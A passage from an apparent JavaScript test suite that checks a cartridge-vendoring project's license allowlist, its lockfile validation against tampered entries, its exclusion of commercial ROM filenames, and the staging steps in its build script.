    raise AssertionError(f"Tampered artifact ({label}) unexpectedly passed validation")

# (a) branch-pinned upstreamUrl
t1 = copy.deepcopy(doc)
t1["cartridges"][0]["upstreamUrl"] = "https://github.com/example/repo/blob/main/cart.ch8"
expect_invalid(t1, "branch-pinned upstreamUrl")

# (b) forbidden GPL-3.0 SPDX
t2 = copy.deepcopy(doc)
t2["cartridges"][0]["spdx"] = "GPL-3.0"
expect_invalid(t2, "GPL-3.0 spdx")

# (c) mismatched totalCartridges
t3 = copy.deepcopy(doc)
t3["totalCartridges"] = t3["totalCartridges"] + 5
expect_invalid(t3, "mismatched totalCartridges")

# (d) duplicate cartridgeId
t4 = copy.deepcopy(doc)
t4["cartridges"][1]["cartridgeId"] = t4["cartridges"][0]["cartridgeId"]
expect_invalid(t4, "duplicate cartridgeId")

print("OK")
`);
  assert.equal(pyRes.status, 0, `catalog.py stale/tampered check failed:\nstdout: ${pyRes.stdout}\nstderr: ${pyRes.stderr}`);
});

// ===========================================================================
// Feature F12 Boundaries (5 tests)
// ===========================================================================

test("F12.T2.1 — check_licenses.py rejects all forbidden & non-allowlisted SPDX expressions including compounds while permitting MPL-2.0 & MIT+NOASSERTION (oracle: check_licenses.py policy)", () => {
  const res = runPythonInline(`
import importlib.util
spec = importlib.util.spec_from_file_location("check_licenses", "pkgs/id/scripts/check_licenses.py")
cl = importlib.util.module_from_spec(spec)
spec.loader.exec_module(cl)

forbidden = [
    "GPL-3.0",
    "GPL-2.0-only",
    "LGPL-2.1",
    "AGPL-3.0",
    "MIT OR GPL-2.0",
    "CC-BY-NC-4.0",
    "MIT AND CC-BY-NC-SA-4.0",
    "WTFPL",
    "BSL-1.0",
    "SSPL-1.0",
    "BUSL-1.1",
    "CC-BY-ND-4.0",
    "Commons-Clause",
]
for expr in forbidden:
    failed = False
    try:
        cl.parse_spdx_expression(expr)
    except cl.PolicyError:
        failed = True
    assert failed, f"Forbidden SPDX expression {expr!r} MUST raise PolicyError"

# Allowed weak copyleft & declared MIT + NOASSERTION
cl.parse_spdx_expression("MPL-2.0")
assert cl.classify_license_state("MIT", "NOASSERTION") == "declared"
print("OK")
`);
  assert.equal(res.status, 0, `License boundary check failed:\nstdout: ${res.stdout}\nstderr: ${res.stderr}`);
});

test("F12.T2.2 — Tampered lockfile branch-pinned URL (/blob/main/) or GPL-3.0 SPDX fails vendor_sync.py --check with exit 1 (oracle: vendor_sync.py validate_lock_file)", (t) => {
  const tmp = createTempDir(t, "id-e2e-r5-lock-");
  const srcCopy = join(tmp, "vendor_sources.json");
  const lockCopy = join(tmp, "vendor_lock.json");
  copyFileSync(resolve(REPO_ROOT, "pkgs/id/scripts/vendor_sources.json"), srcCopy);
  copyFileSync(resolve(REPO_ROOT, "pkgs/id/scripts/vendor_lock.json"), lockCopy);

  // Case 1: mutate one upstreamUrl to branch-pinned /blob/main/
  const lock1 = JSON.parse(readFileSync(lockCopy, "utf8"));
  const firstWithCarts = Object.values(lock1.sources).find((s) => (s.cartridges?.length ?? 0) > 0);
  firstWithCarts.cartridges[0].upstreamUrl = firstWithCarts.cartridges[0].upstreamUrl.replace(/\/[0-9a-f]{40}\//, "/main/");
  writeFileSync(lockCopy, JSON.stringify(lock1, null, 2));

  const res1 = runPython("pkgs/id/scripts/vendor_sync.py", [
    "--check",
    "--sources-file", srcCopy,
    "--lock-file", lockCopy,
  ]);
  assert.equal(res1.status, 1, `Branch-pinned URL in lockfile must fail --check with exit 1, got ${res1.status}`);

  // Case 2: flip declaredSpdx to GPL-3.0
  const lock2 = JSON.parse(readFileSync(resolve(REPO_ROOT, "pkgs/id/scripts/vendor_lock.json"), "utf8"));
  Object.values(lock2.sources)[0].declaredSpdx = "GPL-3.0";
  writeFileSync(lockCopy, JSON.stringify(lock2, null, 2));

  const res2 = runPython("pkgs/id/scripts/vendor_sync.py", [
    "--check",
    "--sources-file", srcCopy,
    "--lock-file", lockCopy,
  ]);
  assert.equal(res2.status, 1, `GPL-3.0 SPDX in lockfile must fail --check with exit 1, got ${res2.status}`);
});

test("F12.T2.3 — Duplicate cartridgeId across two sources in lockfile fails vendor_sync.py --check with exit 1 (oracle: global cartridgeId uniqueness)", (t) => {
  const tmp = createTempDir(t, "id-e2e-r5-dup-");
  const srcCopy = join(tmp, "vendor_sources.json");
  const lockCopy = join(tmp, "vendor_lock.json");
  copyFileSync(resolve(REPO_ROOT, "pkgs/id/scripts/vendor_sources.json"), srcCopy);

  const lock = JSON.parse(readFileSync(resolve(REPO_ROOT, "pkgs/id/scripts/vendor_lock.json"), "utf8"));
  const withCarts = Object.entries(lock.sources).filter(([, s]) => (s.cartridges?.length ?? 0) > 0);
  assert.ok(withCarts.length >= 2);
  withCarts[1][1].cartridges[0].cartridgeId = withCarts[0][1].cartridges[0].cartridgeId;
  writeFileSync(lockCopy, JSON.stringify(lock, null, 2));

  const res = runPython("pkgs/id/scripts/vendor_sync.py", [
    "--check",
    "--sources-file", srcCopy,
    "--lock-file", lockCopy,
  ]);
  assert.equal(res.status, 1, `Duplicate cartridgeId across two sources must fail --check with exit 1, got ${res.status}`);
});

test("F12.T2.4 — Zero excluded commercial/trademarked ROM filenames slipped into vendor_lock.json (oracle: trademark/IP hygiene audit)", () => {
  const lock = JSON.parse(readFileSync(resolve(REPO_ROOT, "pkgs/id/scripts/vendor_lock.json"), "utf8"));
  const forbiddenPatterns = [
    /\btown\.zzt$/i,
    /beyondzork/i,
    /minizork/i,
    /md-sonic/i,
    /finalfantasy/i,
    /arkanoid/i,
    /\bedit\.com$/i,
  ];
  const violations = [];
  for (const [srcId, src] of Object.entries(lock.sources)) {
    for (const c of src.cartridges ?? []) {
      const target = `${c.path ?? ""} ${c.cartridgeId ?? ""}`;
      for (const re of forbiddenPatterns) {
        if (re.test(target)) violations.push(`${srcId}:${c.cartridgeId} (${c.path})`);
      }
    }
  }
  assert.deepEqual(violations, [], `Excluded commercial/trademarked entries found in vendor_lock.json: ${violations.join(", ")}`);
});

test("F12.T2.5 — build-starter.sh stages Round 5 platform modules (vm-watch, vm-replay, vm-telemetry, ram-watch) & vendored cartridge index (oracle: PROJECT.md M4/M5 staging)", async () => {
  const script = await readExplorerFile("build-starter.sh");
  // Strip full-line comments and trailing inline comments so comment-only stubs never pass
  const activeLines = script
    .split(/\r?\n/)
    .map((line) => line.replace(/(?:^|\s)#.*$/, "").trim())
    .filter(Boolean);

  const isStagingCmd = (line) =>
    /(?:^|(?:&&|\|\||;)\s*)(?:cp|install|mv)\s+/.test(line) &&
    /(?:\$dest|\$\{dest\}|target)/.test(line);

  const stagesPlatformMod = (mod) =>
    activeLines.some((line) => {
      if (!isStagingCmd(line) || !/platforms\//.test(line)) return false;
      if (new RegExp(`platforms/${mod}\\.mjs\\b`).test(line)) return true;
      if (/platforms\/vm-\*\.mjs/.test(line) && mod.startsWith("vm-")) return true;
      const braceMatch = line.match(/platforms\/\{([^}]+)\}\.mjs/);
      if (braceMatch) {
        const items = braceMatch[1].split(",").map((s) => s.trim());
        return items.includes(mod);
      }
      return false;
    });

  for (const mod of ["vm-watch", "vm-replay", "vm-telemetry"]) {
    assert.equal(
      stagesPlatformMod(mod),
      true,
      `pkgs/id-explorer/build-starter.sh must stage platforms/${mod}.mjs (explicit or brace-expanded cp/install to $dest/platforms/)`,
    );
  }

  const stagesRamWatch = activeLines.some(
    (line) => isStagingCmd(line) && /platforms\/ram-watch(?:\b|\/)/.test(line),
  );
  assert.equal(
    stagesRamWatch,
    true,
    "pkgs/id-explorer/build-starter.sh must stage platforms/ram-watch into $dest/platforms/",
  );

  const stagesVendoredIndex = activeLines.some(
    (line) =>
      (isStagingCmd(line) || /\bcopyFileSync\b/.test(line)) &&
      /vendored-cartridges\.json/.test(line),
  );
  assert.equal(
    stagesVendoredIndex,
    true,
    "pkgs/id-explorer/build-starter.sh must stage vendored-cartridges.json into $dest",
  );
});
